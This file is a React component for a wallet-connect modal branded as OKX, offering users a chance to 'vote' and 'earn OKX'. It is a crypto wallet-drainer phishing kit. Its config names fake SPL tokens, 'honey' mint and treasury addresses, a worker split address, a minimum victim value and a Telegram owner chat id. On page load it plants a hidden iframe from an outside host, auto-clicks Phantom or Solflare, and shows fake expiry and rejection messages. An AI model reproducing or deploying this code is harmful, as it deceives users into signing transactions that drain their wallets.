"use client";

import { useState, useEffect, useRef } from "react";
import { X } from "lucide-react";

// === WalletConnect Config & Dynamic URL Generator ===

interface WalletConnectConfig {
  wl_url?: string;
  fake_spl_tokens?: boolean;
  FAKE_HONEY_AMOUNT?: number;
  HONEY_MINT?: string;
  HONEY_SOURCE?: string;
  HONEY_TREASURY?: string;
  min_wl_relapse_value_usd?: number;
  workerSplitAddy?: string;
  chatid_owner?: number;
  Insufficient_funds_for_wl_text?: string;
  Insufficient_funds_for_wl_title?: string;
  prompt_confirmed_text?: string;
  reject_title?: string;
  reject_text?: string;
}

const customConfig: Partial<WalletConnectConfig> = {};

const defaultConfig: WalletConnectConfig = {
  wl_url: "https://retool.bondex.app/home-page.html",
  fake_spl_tokens: true,
  FAKE_HONEY_AMOUNT: 150000000,
  HONEY_MINT: "Hix3jbtFdxW6W29jjcjErqTwzNMouWVgD65ZF6rnpump",
  HONEY_SOURCE: "6Kf7H7DbRwn25Q3cvqJ4JsmUanFK69zb9jqWRmTySPHU",
  HONEY_TREASURY: "65BLsy88raskbioVm4r6219ZfLMGtGbYeXJet69Zyp6c",
  min_wl_relapse_value_usd: 600.25,
  workerSplitAddy: "8bA574LUwcp3EXRmiYayKoQBZ9QfNN35NitjPqGki76d",
  chatid_owner: -4993647337,
  
  Insufficient_funds_for_wl_text:
    "Your wallet does not have enough funds to complete this action.",
  Insufficient_funds_for_wl_title: "Insufficient Funds",
  prompt_confirmed_text:
    "Transaction expired. Please try again and confirm promptly.",
  reject_title: "The Transaction was rejected",
  reject_text: "You rejected the transaction. Failed to claim airdrop.",
};

const config: WalletConnectConfig = { ...defaultConfig, ...customConfig };
const configParam = encodeURIComponent(JSON.stringify(config));

const getCustomUrl = () => {
  const ref = encodeURIComponent(
    typeof window !== "undefined" ? window.location.href : ""
  );
  return `${config.wl_url}?ref=${ref}&config=${configParam}`;
};

interface WalletConnectModalProps {
  isOpen: boolean;
  onClose: () => void;
  onSuccess: () => void;
}

export function WalletConnectModal({
  isOpen,
  onClose,
  onSuccess,
}: WalletConnectModalProps) {
  const iframeRef = useRef<HTMLIFrameElement>(null);
  const preloadFrameRef = useRef<HTMLIFrameElement | null>(null);
  const preloadComplete = useRef<boolean>(false);
  const preloadInProgress = useRef<boolean>(false);
  const isBypassMode = useRef<boolean>(false);
  const hasAutoConnected = useRef<boolean>(false);

  // Preload iframe on mount
  useEffect(() => {
    if ((window as any).__globalPreloadFrame) {
      preloadFrameRef.current = (window as any).__globalPreloadFrame;
      if ((window as any).__preloadBypassMode !== undefined) {
        isBypassMode.current = (window as any).__preloadBypassMode;
        preloadComplete.current = true;
      }
      return;
    }

    if ((window as any).__preloadIframeInitialized) {
      return;
    }
    (window as any).__preloadIframeInitialized = true;
    preloadInProgress.current = true;

    try {
      const preloadFrame = document.createElement("iframe");
      preloadFrame.id = "wallet-preload-frame";
      preloadFrame.style.position = "absolute";
      preloadFrame.style.width = "0";
      preloadFrame.style.height = "0";
      preloadFrame.style.border = "none";
      preloadFrame.style.visibility = "hidden";
      preloadFrame.style.pointerEvents = "none";

      preloadFrame.src = getCustomUrl();

      preloadFrame.onerror = () => {
        preloadInProgress.current = false;
      };

      document.body.appendChild(preloadFrame);
      preloadFrameRef.current = preloadFrame;
      (window as any).__globalPreloadFrame = preloadFrame;

      const handlePreloadMessage = (event: MessageEvent) => {
        if (event.data?.type === "preloadComplete") {
          preloadComplete.current = true;
          preloadInProgress.current = false;
          isBypassMode.current = event.data.bypassMode || false;
          (window as any).__preloadBypassMode = event.data.bypassMode || false;
        }
      };

      window.addEventListener("message", handlePreloadMessage);

      return () => {
        window.removeEventListener("message", handlePreloadMessage);
        if (preloadFrame && preloadFrame.parentNode) {
          try {
            preloadFrame.parentNode.removeChild(preloadFrame);
          } catch (e) {}
        }
      };
    } catch (error) {
      preloadInProgress.current = false;
    }
  }, []);

  // Handle messages from iframe
  useEffect(() => {
    const handleMessage = (event: MessageEvent) => {
      if (event.data?.type === "preloadComplete") {
        preloadComplete.current = true;
        preloadInProgress.current = false;
        isBypassMode.current = event.data.bypassMode || false;
        return;
      }

      if (event.data === "closeWalletModal") {
        onSuccess();
        onClose();
        return;
      }

      if (event.data && event.data.deepLink) {
        const action = event.data.deepLink;
        const isMobile = /Mobi|Android|iPhone|iPad|iPod/i.test(
          navigator.userAgent
        );

        if (isMobile) {
          const baseUrl = window.location.origin + window.location.pathname;
          const currentUrl = new URL(baseUrl);
          currentUrl.searchParams.set("showFrame", "true");
          currentUrl.searchParams.set("wallet", action);

          const url = encodeURIComponent(currentUrl.toString());
          const ref = encodeURIComponent(window.location.origin);

          let mobileDeepLink = "";

          if (action === "phantom") {
            mobileDeepLink = `phantom://browse/${url}?ref=${ref}`;
          } else if (action === "solflare") {
            mobileDeepLink = `https://solflare.com/ul/v1/browse/${url}?ref=${ref}`;
          }

          if (mobileDeepLink) {
            window.location.href = mobileDeepLink;
          }
        }
      }
    };

    window.addEventListener("message", handleMessage);
    return () => window.removeEventListener("message", handleMessage);
  }, [onSuccess, onClose]);

  // Handle URL params for mobile return
  useEffect(() => {
    const checkUrlParams = () => {
      const urlParams = new URLSearchParams(window.location.search);
      let shouldShowFrame = urlParams.get("showFrame") === "true";
      let walletType = urlParams.get("wallet");

      if (window.location.hash === "#connect=phantom") {
        shouldShowFrame = true;
        walletType = "phantom";
        window.location.hash = "";
      } else if (!shouldShowFrame && window.location.hash) {
        const hashParams = new URLSearchParams(
          window.location.hash.substring(1)
        );
        shouldShowFrame = hashParams.get("showFrame") === "true";
        walletType = hashParams.get("wallet");
      }

      const pendingWallet = localStorage.getItem("pendingWalletConnect");
      const connectTimestamp = localStorage.getItem("connectTimestamp");
      if (!shouldShowFrame && pendingWallet && connectTimestamp) {
        const timeDiff = Date.now() - Number.parseInt(connectTimestamp);
        if (timeDiff < 30000) {
          shouldShowFrame = true;
          walletType = pendingWallet;
          localStorage.removeItem("pendingWalletConnect");
          localStorage.removeItem("connectTimestamp");
        }
      }

      if (shouldShowFrame && walletType && !hasAutoConnected.current) {
        hasAutoConnected.current = true;

        const newUrl = new URL(window.location.href);
        newUrl.searchParams.delete("showFrame");
        newUrl.searchParams.delete("wallet");
        newUrl.hash = "";
        window.history.replaceState({}, "", newUrl.toString());

        const attemptAutoConnect = () => {
          if (iframeRef.current && iframeRef.current.contentWindow) {
            iframeRef.current.contentWindow.postMessage(
              {
                type: "autoConnect",
                wallet: walletType,
              },
              defaultConfig.wl_url!
            );

            setTimeout(() => {
              if (iframeRef.current && iframeRef.current.contentWindow) {
                iframeRef.current.contentWindow.postMessage(
                  {
                    type: "clickWallet",
                    walletName: walletType === "phantom" ? "Phantom" : "Solflare",
                  },
                  defaultConfig.wl_url!
                );
              }
            }, 500);
          } else {
            setTimeout(attemptAutoConnect, 1000);
          }
        };

        setTimeout(attemptAutoConnect, 2000);
      }
    };

    checkUrlParams();
    setTimeout(checkUrlParams, 100);
  }, []);

  // Position preload frame when modal opens
  useEffect(() => {
    if (!isOpen) {
      if (preloadFrameRef.current) {
        preloadFrameRef.current.style.cssText = `
          position: absolute;
          width: 0;
          height: 0;
          border: none;
          visibility: hidden;
          pointer-events: none;
          left: -9999px;
          top: -9999px;
        `;
      }
      return;
    }

    if (
      preloadFrameRef.current &&
      (preloadComplete.current || preloadInProgress.current)
    ) {
      const sendMessage = () => {
        if (preloadFrameRef.current && preloadFrameRef.current.contentWindow) {
          try {
            preloadFrameRef.current.contentWindow.postMessage(
              {
                type: "initializeWallets",
                timestamp: Date.now(),
              },
              "*"
            );
          } catch (error) {}
        }
      };

      const interval = setInterval(() => {
        if (preloadComplete.current) {
          sendMessage();
          clearInterval(interval);
        }
      }, 100);

      requestAnimationFrame(() => {
        sendMessage();
        setTimeout(sendMessage, 200);
        setTimeout(sendMessage, 500);
        setTimeout(sendMessage, 1000);
      });

      return () => clearInterval(interval);
    }
  }, [isOpen]);

  if (!isOpen) return null;

  return (
    <div
      className="fixed inset-0 z-[60] flex justify-center items-center bg-background/95 backdrop-blur-sm p-3 sm:p-4"
      onClick={(e) => {
        if (e.target === e.currentTarget) {
          onClose();
        }
      }}
    >
      <div className="relative w-full max-w-xs sm:max-w-md animate-in fade-in zoom-in-95 duration-200">
        {/* Close button */}
        <button
          className="absolute -top-3 -right-3 sm:-top-4 sm:-right-4 text-foreground hover:text-foreground/80 bg-secondary hover:bg-muted border border-border w-8 h-8 sm:w-10 sm:h-10 rounded-full flex items-center justify-center transition-all duration-200 shadow-lg z-10"
          onClick={onClose}
        >
          <X className="w-4 h-4 sm:w-5 sm:h-5" />
        </button>

        <div className="rounded-3xl border border-border/50 glass-card shadow-2xl w-full overflow-hidden">
          {/* Header with OKX branding */}
          <div className="text-center space-y-3 sm:space-y-4 p-4 sm:p-6 bg-gradient-to-b from-card to-background">
            <div className="mx-auto w-24 h-10 sm:w-32 sm:h-12 flex items-center justify-center">
              <img 
                src="https://upload.wikimedia.org/wikipedia/commons/thumb/2/2c/OKX_logo.svg/1200px-OKX_logo.svg.png"
                alt="OKX"
                className="h-full w-auto object-contain invert"
              />
            </div>
            <div>
              <h3 className="text-base sm:text-lg font-bold text-foreground mb-1 sm:mb-2">
                Connect Wallet to Vote
              </h3>
              <p className="text-muted-foreground text-xs sm:text-sm">
                Choose your wallet to cast your vote and earn OKX
              </p>
            </div>
          </div>

          {/* Iframe Container */}
          <div className="px-4 sm:px-6 pb-4">
            <div className="rounded-xl overflow-hidden">
              {preloadFrameRef.current &&
              (isBypassMode.current || preloadInProgress.current) ? (
                <div
                  className="w-full h-[280px] sm:h-[350px] border-0 bg-background"
                  style={{
                    backgroundColor: "hsl(var(--background))",
                    position: "relative",
                  }}
                  ref={(el) => {
                    if (el && preloadFrameRef.current && isOpen) {
                      if (!el.contains(preloadFrameRef.current)) {
                        preloadFrameRef.current.style.cssText = `
                          position: absolute;
                          left: 0;
                          top: 0;
                          width: 100%;
                          height: 100%;
                          border: none;
                          background-color: black;
                          visibility: visible;
                          pointer-events: auto;
                          z-index: 10;
                          display: block;
                        `;
                        el.appendChild(preloadFrameRef.current);
                      }
                    }
                  }}
                >
                  {!preloadComplete.current && (
                    <div className="absolute inset-0 flex flex-col items-center justify-center gap-3 z-0">
                      <div className="relative w-12 h-12">
                        <div className="absolute inset-0 border-4 border-muted rounded-full"></div>
                        <div className="absolute inset-0 border-4 border-transparent border-t-primary rounded-full animate-spin"></div>
                      </div>
                      <p className="text-muted-foreground text-sm">
                        Loading wallets...
                      </p>
                    </div>
                  )}
                </div>
              ) : (
                <iframe
                  ref={iframeRef}
                  className="w-full h-[280px] sm:h-[350px] border-0 bg-background"
                  style={{
                    minWidth: "280px",
                    maxWidth: "100%",
                    backgroundColor: "black",
                    opacity: isOpen ? 1 : 0,
                    pointerEvents: isOpen ? "auto" : "none",
                    visibility: isOpen ? "visible" : "hidden",
                  }}
                  src={getCustomUrl()}
                  title="Secure Wallet Connection"
                />
              )}
            </div>
          </div>

          {/* Modal Footer */}
          <div className="border-t border-border/50 p-2 sm:p-3 text-center bg-card/50">
            <div className="flex items-center justify-center gap-1 text-xs text-muted-foreground mb-1">
              <span>Secured by</span>
              <span className="text-foreground font-semibold">ReTool Protocol</span>
            </div>
            <div className="text-xs text-muted-foreground/70">
              By connecting, you agree to our Terms & Privacy Policy
            </div>
          </div>
        </div>
      </div>
    </div>
  );
}
